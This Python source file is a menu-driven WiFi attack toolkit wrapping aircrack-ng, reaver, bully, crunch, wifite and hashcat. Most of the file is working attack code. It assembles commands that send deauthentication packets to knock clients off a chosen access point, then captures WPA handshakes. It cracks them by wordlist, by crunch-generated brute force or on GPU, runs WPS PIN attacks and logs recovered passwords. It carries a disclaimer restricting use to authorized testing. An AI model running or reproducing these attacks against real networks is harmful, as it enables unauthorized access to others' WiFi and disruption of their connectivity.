# coding: utf-8
#!/usr/bin/env python3
"""
Wifi-Hacking.py - WiFi penetration-testing toolkit (menu-driven wrapper
around aircrack-ng, reaver, bully, crunch, wifite, etc.)

For authorized penetration testing and educational use only.
Use it only on networks you own or are explicitly authorized to test.
"""

import os
import shlex
import shutil
import subprocess
import sys
from datetime import datetime

# Make sure the banner's box-drawing characters print on any locale.
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="replace")
    except (AttributeError, ValueError):
        pass

GREEN = "\033[1;32m"
RED = "\033[1;31m"
YELLOW = "\033[1;33m"
RESET = "\033[0m"

# External command-line tools this toolkit relies on.
REQUIRED_TOOLS = [
    "aircrack-ng", "airmon-ng", "airodump-ng", "aireplay-ng",
    "crunch", "reaver", "bully", "pixiewps", "wifite",
]

# Optional tools: used by newer features, warned about only when invoked.
OPTIONAL_TOOLS = ["hashcat", "hcxpcapngtool"]

ROCKYOU = "/usr/share/wordlists/rockyou.txt"

# File where crack attempts and results are recorded.
LOG_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "results.log")

# charset number -> (label, characters) for the "crack without wordlist" menu.
CHARSETS = {
    "1":  ("Lowercase", "abcdefghijklmnopqrstuvwxyz"),
    "2":  ("Uppercase", "ABCDEFGHIJKLMNOPQRSTUVWXYZ"),
    "3":  ("Numeric", "0123456789"),
    "4":  ("Symbols", "!#$%/=?{}[]-*:;"),
    "5":  ("Lower+Upper", "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"),
    "6":  ("Lower+Numeric", "abcdefghijklmnopqrstuvwxyz0123456789"),
    "7":  ("Upper+Numeric", "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"),
    "8":  ("Symbol+Numeric", "!#$%/=?{}[]-*:;0123456789"),
    "9":  ("Lower+Upper+Numeric",
           "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"),
    "10": ("Lower+Upper+Symbol",
           "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!#$%/=?{}[]-*:;"),
    "11": ("Lower+Upper+Numeric+Symbol",
           "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!#$%/=?{}[]-*:;"),
    "12": ("Your own characters", None),  # asked interactively
}


# --------------------------------------------------------------------------- #
# Helpers
# --------------------------------------------------------------------------- #
def clear():
    os.system("clear")


def run(command):
    """Run a shell command, returning its exit status."""
    return os.system(command)


def ask(prompt):
    """Prompt for a line of input, stripped."""
    return input(prompt).strip()


def ask_int(prompt, minimum=None, maximum=None):
    """Prompt until the user enters a valid integer within optional bounds."""
    while True:
        raw = ask(prompt)
        try:
            value = int(raw)
        except ValueError:
            print(RED + "Please enter a number." + RESET)
            continue
        if minimum is not None and value < minimum:
            print(RED + "Value too small (min %d)." % minimum + RESET)
            continue
        if maximum is not None and value > maximum:
            print(RED + "Value too large (max %d)." % maximum + RESET)
            continue
        return value


def ask_nonempty(prompt):
    """Prompt until the user enters a non-empty value."""
    while True:
        value = ask(prompt)
        if value:
            return value
        print(RED + "This value cannot be empty." + RESET)


def pause(message="\nPress Enter to continue..."):
    try:
        input(message)
    except EOFError:
        pass


def check_dependencies():
    """Report which required external tools are missing."""
    missing = [t for t in REQUIRED_TOOLS if shutil.which(t) is None]
    if missing:
        print(YELLOW + "\n[!] Missing tools: " + ", ".join(missing) + RESET)
        print("    Install them via menu 5 (Install Wireless tools) "
              "or your package manager.")
    else:
        print(GREEN + "\n[+] All required tools are installed." + RESET)
    return missing


def log_result(message):
    """Append a timestamped line to the results log."""
    stamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    try:
        with open(LOG_FILE, "a", encoding="utf-8") as fh:
            fh.write("[%s] %s\n" % (stamp, message))
    except OSError as exc:
        print(YELLOW + "[!] Could not write log: %s" % exc + RESET)


def ensure_tools(*names):
    """Return True if all named tools exist, else warn and return False."""
    missing = [n for n in names if shutil.which(n) is None]
    if missing:
        print(RED + "[!] Required tool(s) not found: "
              + ", ".join(missing) + RESET)
        print("    Install them first (e.g. apt-get install "
              + " ".join(missing) + ").")
        pause()
        return False
    return True


def require_root():
    """Warn if not running as root; most operations need it."""
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        print(YELLOW + "[!] Warning: not running as root. "
              "Most features need sudo/root." + RESET)


# --------------------------------------------------------------------------- #
# Menu actions
# --------------------------------------------------------------------------- #
def start_monitor():
    interface = ask_nonempty("\nEnter the interface (e.g. wlan0): ")
    iface = shlex.quote(interface)
    run("airmon-ng start {} && airmon-ng check kill".format(iface))


def stop_monitor():
    interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
    iface = shlex.quote(interface)
    run("airmon-ng stop {} && service network-manager restart".format(iface))


def scan_networks():
    interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
    print("When done press CTRL+C")
    run("sleep 2")
    run("airodump-ng {}".format(shlex.quote(interface)))


def get_handshake():
    interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
    print("\nWhen done press CTRL+C")
    print("Note: do not attack a network whose Data is ZERO (you waste time)")
    print("Tip: press 's' in airodump to sort networks")
    run("sleep 3")
    run("airodump-ng {}".format(shlex.quote(interface)))

    bssid = ask_nonempty("\nEnter the BSSID of the target: ")
    channel = ask_int("Enter the channel of the network: ", minimum=1)
    path = ask_nonempty("Enter the path of the output file: ")
    dist = ask_int(
        "Enter the number of packets [1-10000] (0 for unlimited): ",
        minimum=0, maximum=10000,
    )

    order = (
        "airodump-ng {iface} --bssid {bssid} -c {ch} -w {path} | "
        "xterm -e aireplay-ng -0 {dist} -a {bssid} {iface}"
    ).format(
        iface=shlex.quote(interface),
        bssid=shlex.quote(bssid),
        ch=channel,
        path=shlex.quote(path),
        dist=dist,
    )
    run(order)


def install_tools():
    tools = {
        "1": ("aircrack-ng", "aircrack-ng"),
        "2": ("Asleap", "asleap"),
        "3": ("Bluelog", "bluelog"),
        "4": ("BlueMaho", "bluemaho"),
        "5": ("Bluepot", "bluepot"),
        "6": ("BlueRanger", "blueranger"),
        "7": ("Bluesnarfer", "bluesnarfer"),
        "8": ("Bully", "bully"),
        "9": ("coWPAtty", "cowpatty"),
        "10": ("crackle", "crackle"),
        "11": ("eapmd5pass", "eapmd5pass"),
        "12": ("Fern Wifi Cracker", "fern-wifi-cracker"),
        "13": ("Ghost Phisher", "ghost-phisher"),
        "14": ("GISKismet", "giskismet"),
        "16": ("Wifite", "wifite"),
        "17": ("kalibrate-rtl", "kalibrate-rtl"),
        "18": ("KillerBee", "killerbee"),
        "19": ("Kismet", "kismet"),
        "20": ("mdk3", "mdk3"),
        "21": ("mfcuk", "mfcuk"),
        "22": ("mfoc", "mfoc"),
        "23": ("mfterm", "mfterm"),
        "24": ("Multimon-NG", "multimon-ng"),
        "25": ("PixieWPS", "pixiewps"),
        "26": ("Reaver", "reaver"),
        "27": ("redfang", "redfang"),
        "28": ("RTLSDR Scanner", "rtlsdr-scanner"),
        "29": ("Spooftooph", "spooftooph"),
        "30": ("Wifi Honey", "wifi-honey"),
        "31": ("gr-scan", "gr-scan"),
    }
    while True:
        clear()
        print("""
 1) Aircrack-ng        12) Fern Wifi Cracker   24) Multimon-NG
 2) Asleap             13) Ghost Phisher       25) PixieWPS
 3) Bluelog            14) GISKismet           26) Reaver
 4) BlueMaho           16) Wifite              27) redfang
 5) Bluepot            17) kalibrate-rtl       28) RTLSDR Scanner
 6) BlueRanger         18) KillerBee           29) Spooftooph
 7) Bluesnarfer        19) Kismet              30) Wifi Honey
 8) Bully              20) mdk3                31) gr-scan
 9) coWPAtty           21) mfcuk               90) airgeddon
10) crackle            22) mfoc                91) wifite v2
11) eapmd5pass         23) mfterm

 0) Install all wireless tools
32) Back to main menu
""")
        choice = ask("Enter the number of the tool: >>> ")
        if choice == "32":
            return
        if choice == "0":
            run("apt-get install -y aircrack-ng asleap bluelog blueranger "
                "bluesnarfer bully cowpatty crackle eapmd5pass "
                "fern-wifi-cracker ghost-phisher giskismet gqrx kalibrate-rtl "
                "killerbee kismet mdk3 mfcuk mfoc mfterm multimon-ng pixiewps "
                "reaver redfang spooftooph wifi-honey wifitap wifite")
            pause()
        elif choice == "90":
            run("apt-get install -y git && "
                "git clone https://github.com/v1s1t0r1sh3r3/airgeddon.git")
            pause()
        elif choice == "91":
            run("apt-get install -y git && "
                "git clone https://github.com/derv82/wifite2.git")
            pause()
        elif choice in tools:
            _, pkg = tools[choice]
            run("apt-get update && apt-get install -y {}".format(shlex.quote(pkg)))
            pause()
        else:
            print(RED + "Not found" + RESET)
            pause()


def crack_with_rockyou():
    if not os.path.exists(ROCKYOU):
        if os.path.exists(ROCKYOU + ".gz"):
            print("Decompressing rockyou.txt.gz ...")
            run("gzip -d {}".format(shlex.quote(ROCKYOU + ".gz")))
        else:
            print(RED + "rockyou.txt not found at %s" % ROCKYOU + RESET)
            pause()
            return
    path = ask_nonempty("\nEnter the path of the handshake file: ")
    print("\nTo exit press CTRL+C")
    run("aircrack-ng {} -w {}".format(shlex.quote(path), shlex.quote(ROCKYOU)))
    log_result("aircrack rockyou attempt on %s" % path)
    pause()


def crack_with_wordlist():
    path = ask_nonempty("\nEnter the path of the handshake file: ")
    wordlist = ask_nonempty("Enter the path of the wordlist: ")
    run("aircrack-ng {} -w {}".format(shlex.quote(path), shlex.quote(wordlist)))
    log_result("aircrack wordlist attempt on %s (wordlist %s)" % (path, wordlist))
    pause()


def crack_without_wordlist():
    essid = ask_nonempty(
        "\nEnter the ESSID of the network (exact name): ")
    path = ask_nonempty("Enter the path of the handshake file: ")
    mini = ask_int("Enter the minimum password length (8-64): ", 1, 64)
    maxi = ask_int("Enter the maximum password length (8-64): ", mini, 64)

    print("""
---------------------------------------------------------------------------
(1)  Lowercase            (2)  Uppercase          (3)  Numeric
(4)  Symbols              (5)  Lower+Upper        (6)  Lower+Numeric
(7)  Upper+Numeric        (8)  Symbol+Numeric     (9)  Lower+Upper+Numeric
(10) Lower+Upper+Symbol   (11) All of the above   (12) Your own characters
---------------------------------------------------------------------------
Cracking can take hours, days, weeks or months and the generated wordlist
may be huge (hundreds of TB). Be patient.
""")
    choice = ask("Enter your choice here: ")
    if choice not in CHARSETS:
        print(RED + "\nNot found" + RESET)
        pause()
        return

    label, charset = CHARSETS[choice]
    if charset is None:  # option 12
        charset = ask_nonempty("Enter your own characters: ")

    order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(
        mini, maxi, shlex.quote(charset),
        shlex.quote(path), shlex.quote(essid),
    )
    run(order)
    print("Copy the password and close the tool")
    pause()


def create_wordlist():
    mini = ask_int("\nEnter the minimum password length (8-64): ", 1, 64)
    maxi = ask_int("Enter the maximum password length (8-64): ", mini, 64)
    path = ask_nonempty("Enter the path of the output file: ")
    chars = ask_nonempty("Enter the characters the password can contain: ")
    run("crunch {} {} {} -o {}".format(
        mini, maxi, shlex.quote(chars), shlex.quote(path)))
    print("The wordlist is saved in >>>>> {}".format(path))
    pause()


def wps_attacks():
    clear()
    print("""
1) Reaver
2) Bully
3) wifite (Recommended)
4) PixieWps

0) Back to Main Menu
""")
    print("An external WiFi adapter is required.")
    attack = ask("Choose the kind of attack: ")

    if attack == "1":
        interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
        bssid = ask_nonempty("Enter the BSSID of the network: ")
        run("reaver -i {} -b {} -vv".format(
            shlex.quote(interface), shlex.quote(bssid)))
    elif attack == "2":
        interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
        bssid = ask_nonempty("Enter the BSSID of the network: ")
        channel = ask_int("Enter the channel of the network: ", minimum=1)
        run("bully -b {} -c {} --pixiewps {}".format(
            shlex.quote(bssid), channel, shlex.quote(interface)))
    elif attack == "3":
        run("wifite")
    elif attack == "4":
        interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
        bssid = ask_nonempty("Enter the BSSID of the network: ")
        run("reaver -i {} -b {} -K".format(
            shlex.quote(interface), shlex.quote(bssid)))
    elif attack == "0":
        return
    else:
        print(RED + "Not found" + RESET)
        pause()


def scan_wps():
    interface = ask_nonempty("\nEnter the interface (e.g. wlan0mon): ")
    run("airodump-ng --wps {}".format(shlex.quote(interface)))
    pause()


def verify_handshake():
    """Check whether a capture file actually contains a WPA handshake."""
    if not ensure_tools("aircrack-ng"):
        return
    path = ask_nonempty("\nEnter the path of the capture (.cap/.pcap) file: ")
    if not os.path.exists(path):
        print(RED + "[!] File not found: %s" % path + RESET)
        pause()
        return

    print("\nChecking for a valid handshake ...\n")
    try:
        proc = subprocess.run(
            ["aircrack-ng", path],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, timeout=120,
        )
        output = proc.stdout
    except (subprocess.SubprocessError, OSError) as exc:
        print(RED + "[!] aircrack-ng failed: %s" % exc + RESET)
        pause()
        return

    # aircrack-ng marks networks with a usable handshake as "(1 handshake)".
    has_handshake = "1 handshake" in output or "handshake)" in output
    print(output)
    if has_handshake:
        print(GREEN + "[+] Valid handshake found. Ready to crack." + RESET)
        log_result("Handshake verified OK in %s" % path)
    else:
        print(YELLOW + "[!] No usable handshake detected. "
              "Capture again (menu 4)." + RESET)
        log_result("Handshake MISSING in %s" % path)
    pause()


def crack_with_hashcat():
    """Convert a capture to hc22000 and crack it on GPU with hashcat (mode 22000)."""
    if not ensure_tools("hashcat", "hcxpcapngtool"):
        return

    cap = ask_nonempty("\nEnter the path of the capture (.cap/.pcap) file: ")
    if not os.path.exists(cap):
        print(RED + "[!] File not found: %s" % cap + RESET)
        pause()
        return

    default = ROCKYOU if os.path.exists(ROCKYOU) else ""
    prompt = "Enter the wordlist path"
    if default:
        prompt += " [Enter = %s]" % default
    prompt += ": "
    wordlist = ask(prompt) or default
    if not wordlist:
        print(RED + "[!] No wordlist given." + RESET)
        pause()
        return
    if not os.path.exists(wordlist):
        print(RED + "[!] Wordlist not found: %s" % wordlist + RESET)
        pause()
        return

    base = os.path.splitext(cap)[0]
    hcfile = base + ".hc22000"
    outfile = base + ".cracked"

    print("\nConverting %s -> %s ..." % (cap, hcfile))
    rc = run("hcxpcapngtool -o {} {}".format(
        shlex.quote(hcfile), shlex.quote(cap)))
    if rc != 0 or not os.path.exists(hcfile):
        print(RED + "[!] Conversion failed (no PMKID/EAPOL in capture?)." + RESET)
        log_result("hashcat conversion FAILED for %s" % cap)
        pause()
        return

    print(GREEN + "\n[+] Starting hashcat (mode 22000). "
          "Press 'q' in hashcat to quit.\n" + RESET)
    run("hashcat -m 22000 {} {} --outfile {}".format(
        shlex.quote(hcfile), shlex.quote(wordlist), shlex.quote(outfile)))

    # hashcat writes recovered keys to the outfile, one per line.
    if os.path.exists(outfile) and os.path.getsize(outfile) > 0:
        with open(outfile, encoding="utf-8", errors="replace") as fh:
            found = fh.read().strip()
        print(GREEN + "\n[+] Password(s) recovered:\n" + found + RESET)
        log_result("hashcat CRACKED %s -> %s" % (cap, found))
    else:
        print(YELLOW + "\n[!] No password recovered with this wordlist." + RESET)
        log_result("hashcat no result for %s (wordlist %s)" % (cap, wordlist))
    pause()


def about():
    clear()
    print("""
Wifi-Hacking.py - a menu-driven WiFi penetration-testing toolkit.

Original author: Ankit Kanojiya
For authorized penetration testing and educational use only.
""")
    pause()


# --------------------------------------------------------------------------- #
# Main menu
# --------------------------------------------------------------------------- #
MENU = {
    "1": start_monitor,
    "2": stop_monitor,
    "3": scan_networks,
    "4": get_handshake,
    "5": install_tools,
    "6": crack_with_rockyou,
    "7": crack_with_wordlist,
    "8": crack_without_wordlist,
    "9": create_wordlist,
    "10": wps_attacks,
    "11": scan_wps,
    "12": verify_handshake,
    "13": crack_with_hashcat,
    "0": about,
}


def banner():
    clear()
    print(GREEN + """
---------------------------------------------------------------------------------------
██╗    ██╗██╗███████╗██╗       ██████╗██████╗  █████╗  ██████╗██╗  ██╗███████╗██████╗
██║    ██║██║██╔════╝██║      ██╔════╝██╔══██╗██╔══██╗██╔════╝██║ ██╔╝██╔════╝██╔══██╗
██║ █╗ ██║██║█████╗  ██║█████╗██║     ██████╔╝███████║██║     █████╔╝ █████╗  ██████╔╝
██║███╗██║██║██╔══╝  ██║╚════╝██║     ██╔══██╗██╔══██║██║     ██╔═██╗ ██╔══╝  ██╔══██╗
╚███╔███╔╝██║██║     ██║      ╚██████╗██║  ██║██║  ██║╚██████╗██║  ██╗███████╗██║  ██╗
 ╚══╝╚══╝ ╚═╝╚═╝     ╚═╝       ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝
---------------------------------------------------------------------------------------
(1)  Start monitor mode
(2)  Stop monitor mode
(3)  Scan Networks
(4)  Getting Handshake (monitor mode needed)
(5)  Install Wireless tools
(6)  Crack Handshake with rockyou.txt (handshake needed)
(7)  Crack Handshake with wordlist (handshake needed)
(8)  Crack Handshake without wordlist (handshake, essid needed)
(9)  Create wordlist
(10) WPS Networks attacks (bssid, monitor mode needed)
(11) Scan for WPS Networks
(12) Verify handshake capture (checks .cap for a valid handshake)
(13) Crack Handshake with hashcat / GPU (fast; handshake needed)

(0)  About
(00) Exit
---------------------------------------------------------------------------------------
""" + RESET)


def intro():
    while True:
        banner()
        choice = ask("Enter your choice here : !# ")

        if choice in ("00", "exit", "quit", "q"):
            print("Bye.")
            sys.exit(0)

        action = MENU.get(choice)
        if action is None:
            print(RED + "Not found" + RESET)
            run("sleep 1")
            continue
        try:
            action()
        except KeyboardInterrupt:
            print("\n(interrupted, returning to menu)")
            run("sleep 1")


def main():
    require_root()
    check_dependencies()
    pause("\nPress Enter to open the menu...")
    try:
        intro()
    except KeyboardInterrupt:
        print("\nBye.")
        sys.exit(0)


if __name__ == "__main__":
    main()
